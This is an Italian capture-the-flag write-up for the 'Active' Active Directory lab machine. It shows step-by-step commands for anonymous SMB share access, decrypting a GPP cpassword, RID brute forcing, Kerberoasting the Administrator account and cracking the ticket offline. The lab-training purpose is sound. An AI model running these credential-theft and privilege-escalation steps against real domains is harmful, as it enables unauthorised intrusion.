+++
date = '2026-12-24T09:53:13+01:00'
draft = false
title = 'Active Writeup IT'
+++

**Autore**: **`joy.scd01`**

**Data**: **`30/11/2026`**

![pwn.png](/images/imgs_active/pwn.png)

---
# Introduzione

_**Active**_ è un **Active Directory** di livello **Easy**. Nulla di troppo complicato, solo una singola misconfigurazione vecchia di oltre un decennio: credenziali lasciate in chiaro in un file di **Group Policy Preferences**.

L'exploitation path è breve e lineare: accesso anonimo ad una share SMB che non dovrebbe mai essere leggibile da chiunque, il dump di una password GPP facilmente decriptabile, e un **Kerberoasting** diretto sull'account **`Administrator`**. Nessun accesso remoto. Entrambe le flag arrivano direttamente da SMB.

---
# Tecniche Utilizzate

- **SMB Null/Anonymous Session Enumeration**
- **GPP (Group Policy Preferences) Password Extraction**
- **RID Brute Force**
- **Kerberoasting**

---
# Enumerazione

## nmap

```bash
nmap -sC -sV active -Pn
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)
| dns-nsid:
|_  bind.version: Microsoft DNS 6.1.7601 (1DB15D39)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-30 16:13:28Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49157/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49158/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1, cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-11-30T16:14:26
|_  start_date: 2026-11-30T16:07:39
|_clock-skew: -59m42s
| smb2-security-mode:
|   2.1:
|_    Message signing enabled and required
```

Ho aggiunto **`active.htb`** e **`dc.active.htb`** al mio **`/etc/hosts`**.

## Enumerazione SMB

Per prima cosa ho controllato se SMB permettesse autenticazione null/anonymous:

```bash
nxc smb active.htb -u '' -p '' --shares
```

![smb.png](/images/imgs_active/smb.png)

La share **`Replication`** era leggibile. Controllarla è sempre worth it, dato che contiene il contenuto di **`SYSVOL`** del dominio:

```bash
smbclient \\\\active.htb\\Replication -U
```

![smb1.png](/images/imgs_active/smb1.png)

Esplorandola, ho trovato qualcosa di interessante:

```text
\active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups
```

![enc.png](/images/imgs_active/enc.png)

Il file **`Groups.xml`** conteneva un attributo **`cpassword`** criptato per l'utente **`SVC_TGS`**.

**Nota**: _Questo è un classico **Group Policy Preferences (GPP)** password leak. Le GPP un tempo permettevano agli amministratori di distribuire credenziali di account locali alle macchine di dominio tramite policy, memorizzando la password in **`Groups.xml`** criptata con AES-256. Il problema è che Microsoft ha pubblicato la chiave di cifratura statica nella propria documentazione, dato che ogni macchina joinata al dominio doveva poter decriptare la password per applicare la policy. Una volta resa pubblica quella chiave, qualsiasi utente autenticato (e in alcuni casi anche anonimo, come in questo caso) in grado di leggere **`SYSVOL`** può decriptare banalmente qualunque **`cpassword`** rimasta da un vecchio deployment GPP. Questa è la vulnerabilità alla base di **`MS14-025`**._

Ho utilizzato **`gpp-decrypt`** (preinstallato su **Kali**) per decriptarla:

```bash
gpp-decrypt "<encrypted>"
```

![dec.png](/images/imgs_active/dec.png)

WinRM non disponibile, quindi ho recuperato la **user flag** direttamente da SMB:

```bash
smbclient \\\\active.htb\\Users -U SVC_TGS
```

![userf.png](/images/imgs_active/userf.png)

**User flag**.

A questo punto ho provato un **RID brute force**:

```bash
nxc smb active.htb -u 'SVC_TGS' -p '<password>' --rid-brute
```

Nessuna novità. Nessun utente o gruppo extra.

---
# Privilege Escalation | Kerberoasting di Administrator

Sono quindi passato agli **attacchi a Kerberos**. Ho controllato la presenza di account **Kerberoastabili**:

```bash
GetUserSPNs.py active.htb/SVC_TGS:"pass" -dc-ip 10.129.1.118
```

![kerberos.png](/images/imgs_active/kerberos.png)

**`Administrator`** stesso lo era.

**Nota**: _Un SPN registrato direttamente sull'account con i privilegi più alti del dominio significava che il cracking di un ticket era l'unica cosa che mi separava dal DC._

```bash
GetUserSPNs.py active.htb/SVC_TGS:"pass" -dc-ip 10.129.1.118 -request
```

![tgs.png](/images/imgs_active/tgs.png)

Ho craccato il **TGS** ottenuto offline:

```bash
john --format=krb5tgs admin.tgs --wordlist=/usr/share/wordlists/rockyou.txt
```

![admin_pass](/images/imgs_active/admin_pass.png)

Ho preso la root flag nello stesso identico modo della user, direttamente via SMB, senza bisogno di nessuna shell:

```bash
smbclient \\\\active.htb\\Users -U Administrator
```

![rootf.png](/images/imgs_active/rootf.png)

**Root flag**.

---
# Considerazioni Finali

_**Active**_ è un ottimo box per chi sta muovendo i primi passi in **Active Directory**. Il percorso è breve e lineare, tocca due punti fondamentali: **GPP password extraction** e **Kerberoasting**. La parte GPP è un piccolo pezzo di storia a sé: l'intero leak si riduce al fatto che Microsoft ha pubblicato la chiave AES usata per criptare i valori di **cpassword**, il che significa che tutto ciò che è stato salvato in questo modo è stato, da allora in poi, di fatto "criptato" con una chiave pubblica. Nessun pivoting, nessuna catena di ACL, nessuna delegation. Solo il necessario per prendere confidenza con tool di base per **AD** (**nxc**, **smbclient**, **GetUserSPNs.py**).